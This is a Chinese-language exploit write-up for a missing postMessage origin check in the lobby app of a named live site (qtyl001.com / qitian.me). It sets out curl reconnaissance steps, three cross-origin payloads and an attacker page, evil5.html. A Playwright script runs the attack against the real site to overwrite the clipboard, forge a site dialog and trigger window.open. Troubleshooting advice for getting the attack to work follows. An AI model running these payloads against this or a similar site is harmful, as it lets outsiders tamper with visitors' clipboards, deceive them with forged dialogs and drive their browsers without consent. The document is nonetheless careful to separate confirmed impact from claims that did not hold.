# qtyl001.com / qitian.me 大厅 SPA 全局 message 监听不校验 origin

## 0. 结论与边界

- 组件：大厅 SPA 的启动包 `theme-0/chunk-closure-startup.<hash>.js`（本目标实测 hash `f5gver4-`），函数 `useGlobalEventListener` 注册了全局 `window.addEventListener('message', ...)`。
- 缺陷：两条分支都在 origin 校验之前/之外执行：
  - `if (r.eventType === `onBroadcast`) { yS(r.type).emit(r.payload); return }` —— 任意 type 直接 emit 到内部事件总线；
  - `EVENT_CUSTOMIZE_COPY` 位于 `i = [...].includes(r.type)` 白名单内，只按 `type` 匹配（**不需要 eventType 字段**）。
- 已验证影响（访客态，无需登录）：
  1. **跨源覆盖剪贴板**：目标页执行 `document.execCommand('copy')`，写入内容即攻击者 payload；
  2. **伪造站内对话框**：`RESPONSE_ERROR_DIALOG` 渲染出内容任意的「Reminder」弹窗（**文本级**，HTML 只当字面量显示，未构成注入）；
  3. **驱动站内 window.open**：`openUrlByIframe` 事件使目标页以指定 URL 调 `window.open`。
- 未成立（不要写成实锤）：跨源直接写 localStorage/sessionStorage；`UPDATE_TOKEN_BY_RES` 在本目标不写存储；`/pages/game` 的 `document.write` sink 未被闭合为 XSS。

## 1. 前置条件

1. 受害者浏览器同时打开目标站 `/home/*` SPA（例如 `https://qtyl001.com/home/event`，访客态即可）与攻击者页面（popup 或 iframe 均可）；
2. 目标响应无 `Content-Security-Policy`、无 `X-Frame-Options`、无 `Cross-Origin-Opener-Policy`（每次打点前用 curl 复核，站点配置可能变化）；
3. 攻击者页面在任意源（http/https、甚至 file/本地服务器）即可。

## 2. 打点与静态判据（约 30 秒）

```bash
curl -sD- -o /dev/null https://qtyl001.com/home/event
# 判据：HTTP 200；响应头无 Content-Security-Policy / X-Frame-Options / Cross-Origin-Opener-Policy

curl -s https://qtyl001.com/home/event | grep -oE '[^"'\'']*chunk-closure-startup[^"'\'']*\.js'
# 取到 theme-0/chunk-closure-startup.<hash>.js

curl -s https://qtyl001.com/<上一步的 chunk 路径> -o startup.js
grep -o 'onBroadcast' startup.js
grep -o 'yS(r.type).emit(r.payload)' startup.js
grep -o 'EVENT_CUSTOMIZE_COPY' startup.js
```

关键源码形态（本目标 `chunk-closure-startup.f5gver4-.js`）：

```js
// useGlobalEventListener 内部
let i = [ /* ...白名单... */ ];          // EVENT_CUSTOMIZE_COPY 在 i 里
...
if (i.includes(r.type)) { /* 直接处理：COPY 分支会调 document.execCommand('copy') */ }
...
if (r.eventType === `onBroadcast`) {
  yS(r.type).emit(r.payload);             // ← 先派发
  return;                                 // ← 直接 return，没有 e.origin 校验
}
```

判据：`yS(r.type).emit` 之前/之后**没有** `e.origin` 比较；同文件里其它监听器（如 lobbyPwa 的 `o.has(e.origin)` 白名单）可作对照，说明是全局总线漏校验，而不是整个站都不做。

## 3. 三条已验证消息（在攻击者页面执行）

设 `w` 为 `window.open('https://qtyl001.com/home/event')` 返回的句柄（或 iframe.contentWindow），等 SPA 启动 10s 以上再发。

### 3.1 跨源覆盖剪贴板（注意：不带 eventType）

```js
w.postMessage({ type: 'EVENT_CUSTOMIZE_COPY', payload: { value: 'COPY_PROBE_11510' } }, '*');
```

判据：目标页 `document.execCommand('copy')` 被调用，且 `window.getSelection().toString()` 等于 `COPY_PROBE_11510`。这是白名单分支，只按 `type` 匹配，`eventType` 写不写都行（写了走另一条分支，别因此误判）。

### 3.2 伪造站内对话框（文本级）

```js
w.postMessage({
  eventType: 'onBroadcast',
  type: 'RESPONSE_ERROR_DIALOG',
  payload: { message: 'PM_PROBE_11510' }
}, '*');
```

判据：目标页出现站内对话框「Reminder / PM_PROBE_11510」。

边界：把 message 换成 `<img src=x onerror=...>`，页面只显示字面文本——`document.querySelectorAll("img[src='x']").length === 0`，`document.title` 不变。**不是 HTML 注入/XSS**。

### 3.3 驱动站内 window.open

```js
w.postMessage({
  eventType: 'onBroadcast',
  type: 'openUrlByIframe',
  payload: { type: 'openUrlByIframe', url: 'https://qtyl001.com/pages/loading/index.html?pmprobe=11510' }
}, '*');
```

判据：目标页 `window.open` 被真实调用，实参即 payload.url（在目标页注入 `window.open` 包装记录实参）。本次只验证了同站 URL，站外域是否被内部 `sz()` 之类过滤未测，使用前先验证。

## 4. 复现脚本

### 4.1 攻击者页 evil5.html（任意源）

```html
<!doctype html><meta charset="utf-8"><title>sender</title>
<script>
window.__w = null;
window.__open = (u) => { window.__w = window.open(u); return !!window.__w };
window.__send = (d) => { try { window.__w.postMessage(d, '*'); return 'sent' } catch (e) { return String(e) } };
</script>
```

### 4.2 Playwright 驱动（探针 + 三条消息）

```python
import json, os, time, threading, http.server, functools
from playwright.sync_api import sync_playwright

TARGET = "https://qtyl001.com/home/event"
OUT = os.path.dirname(os.path.abspath(__file__))
PORT = 18281
PROXY = None   # 需要时填 {"server": "http://127.0.0.1:21130", "bypass": "127.0.0.1,localhost"}

srv = http.server.ThreadingHTTPServer(
    ("127.0.0.1", PORT),
    functools.partial(http.server.SimpleHTTPRequestHandler, directory=OUT))
threading.Thread(target=srv.serve_forever, daemon=True).start()

# 在目标页注入探针：记录 window.open 实参、execCommand 调用+选区、clipboard.writeText
INIT = r"""
(()=>{
  window.__probe = {opens: [], execs: [], writes: []};
  const ow = window.open;
  window.open = function(){ try{ window.__probe.opens.push(Array.from(arguments).map(String)) }catch(_){}
    return ow.apply(window, arguments) };
  const oe = document.execCommand.bind(document);
  document.execCommand = function(c){ try{ window.__probe.execs.push(c + '|' + String(window.getSelection())) }catch(_){}
    return oe.apply(document, arguments) };
  if (navigator.clipboard && navigator.clipboard.writeText) {
    const wt = navigator.clipboard.writeText.bind(navigator.clipboard);
    navigator.clipboard.writeText = function(t){ try{ window.__probe.writes.push(String(t)) }catch(_){}
      return wt(t) };
  }
})()
"""

SNAP = r"""
()=>{
  const ls = {}; try{ for(let i=0;i<localStorage.length;i++){const k=localStorage.key(i);ls[k]=String(localStorage.getItem(k)).slice(0,300)} }catch(e){}
  return {
    url: location.href, title: document.title, ls,
    iframes: [...document.querySelectorAll('iframe')].map(e=>({id:e.id, src:e.getAttribute('src'), w:e.offsetWidth, h:e.offsetHeight})),
    imgs: document.querySelectorAll("img[src='x']").length,
    dialogText: Array.from(document.querySelectorAll('[class*=dialog],[class*=modal]'))
                  .map(e=>String(e.innerText||'')).filter(Boolean).join(' || ').slice(0,600),
    probe: window.__probe || null
  };
}
"""

with sync_playwright() as p:
    br = p.chromium.launch(executable_path="/usr/bin/google-chrome", headless=True,
        args=["--no-sandbox", "--disable-popup-blocking", "--ignore-certificate-errors"])
    ctx = br.new_context(ignore_https_errors=True, viewport={"width":1280,"height":900}, proxy=PROXY)
    ctx.add_init_script(INIT)
    atk = ctx.new_page()
    atk.goto(f"http://127.0.0.1:{PORT}/evil5.html")
    with atk.expect_popup(timeout=60000) as pi:
        atk.evaluate("u=>window.__open(u)", TARGET)
    vic = pi.value
    for _ in range(12):            # 等 SPA 主体加载完
        time.sleep(3)
        try:
            if len(vic.content()) > 60000: break
        except Exception: pass
    time.sleep(8)                  # 再等启动 chunk 把监听器挂上

    def send(name, data, wait=3):
        atk.evaluate("d=>window.__send(d)", data)
        time.sleep(wait)
        s = vic.evaluate(SNAP)
        print(name, json.dumps({k: s[k] for k in ('title','imgs','dialogText','probe')}, ensure_ascii=False)[:900])
        return s

    send("copy",    {"type": "EVENT_CUSTOMIZE_COPY", "payload": {"value": "COPY_PROBE_11510"}})
    send("dialog",  {"eventType": "onBroadcast", "type": "RESPONSE_ERROR_DIALOG", "payload": {"message": "PM_PROBE_11510"}})
    send("openurl", {"eventType": "onBroadcast", "type": "openUrlByIframe",
                     "payload": {"type": "openUrlByIframe", "url": "https://qtyl001.com/pages/loading/index.html?pmprobe=11510"}})
    br.close()

srv.shutdown()
```

期望输出（本次实测）：

- `copy` → `probe.execs` 含 `"copy|COPY_PROBE_11510"`；
- `dialog` → `dialogText` 含 `Reminder\nPM_PROBE_11510`，`imgs` 为 0、`title` 不变；
- `openurl` → `probe.opens` 含 `["https://qtyl001.com/pages/loading/index.html?pmprobe=11510"]`。

## 5. 判据汇总（看到现象才算成立）

| 原语 | 判据 |
|---|---|
| 剪贴板覆盖 | `document.execCommand` 被调用且 selection == 攻击者 value |
| 对话框伪造 | 目标页出现攻击者文本的 Reminder 弹窗，且无对应 img/DOM 元素 |
| window.open 驱动 | 目标页 window.open 实参 == 攻击者 URL |
| 跨源确实进入 | 目标页注入的 message 包装记录到 `origin=http://127.0.0.1:<port>` |

阴性对照：发一个未注册的 type（如 `NOT_A_REAL_EVENT_XYZ`），应在 `yS(type).emit` 处抛错、无状态变化。用它排除"监听器其实压根没挂上"的假阳性。

## 6. 边界与阴性结论（本目标实测）

- `UPDATE_TOKEN_BY_RES`（payload `{token,newjwt}`）在本目标**未写入** localStorage/sessionStorage——不要照搬同模板其它站的"跨源会话固定"结论，必须逐站复验。
- 跨源直接读写 localStorage/sessionStorage 不成立（同源策略），只有站内事件处理器自己写才有机会。
- `/pages/game` 的 `document.write` sink 未被本入口闭合，未获得同源持久 XSS。
- `RESPONSE_ERROR_DIALOG` 是文本渲染，不是 `dangerouslySetInnerHTML`。

## 7. 失败常见原因

1. **popup 被拦**：真实浏览器需一次用户手势；headless 加 `--disable-popup-blocking`，或改用 iframe + `contentWindow.postMessage`（先确认无 X-Frame-Options / CSP frame-ancestors）。
2. **发早了**：SPA 启动 chunk 未执行完，监听器还没挂。等 10s 以上，或轮询 localStorage 出现 `web__lobby__persisted__*` 键后再发。
3. **字段形状不对**：白名单分支（EVENT_CUSTOMIZE_COPY）只认 `type`；总线分支要求 `eventType:'onBroadcast'` + `type` + `payload`。对象与 JSON 字符串两种形态都可试一次。
4. **事件名写错**：`yS(type)` 返回 undefined 时 `.emit` 直接抛错，控制台可见；事件名从 chunk 的注册表/常量里 grep。
5. **只看文件里出现过 origin 就判否**：本项目分支顺序是 emit 在 origin 判断之前且直接 return，只看关键字会误判。
6. **走代理**：本地有代理时，Playwright 的 proxy 要把 `127.0.0.1,localhost` 放进 bypass，否则攻击者页也走代理，`expect_popup` 拿不到句柄；curl 侧加 `--noproxy '*'` 直连目标。
7. **版本变化**：chunk hash 与白名单内容随发布变化，每次都重新抓包确认，不要硬编码 URL。
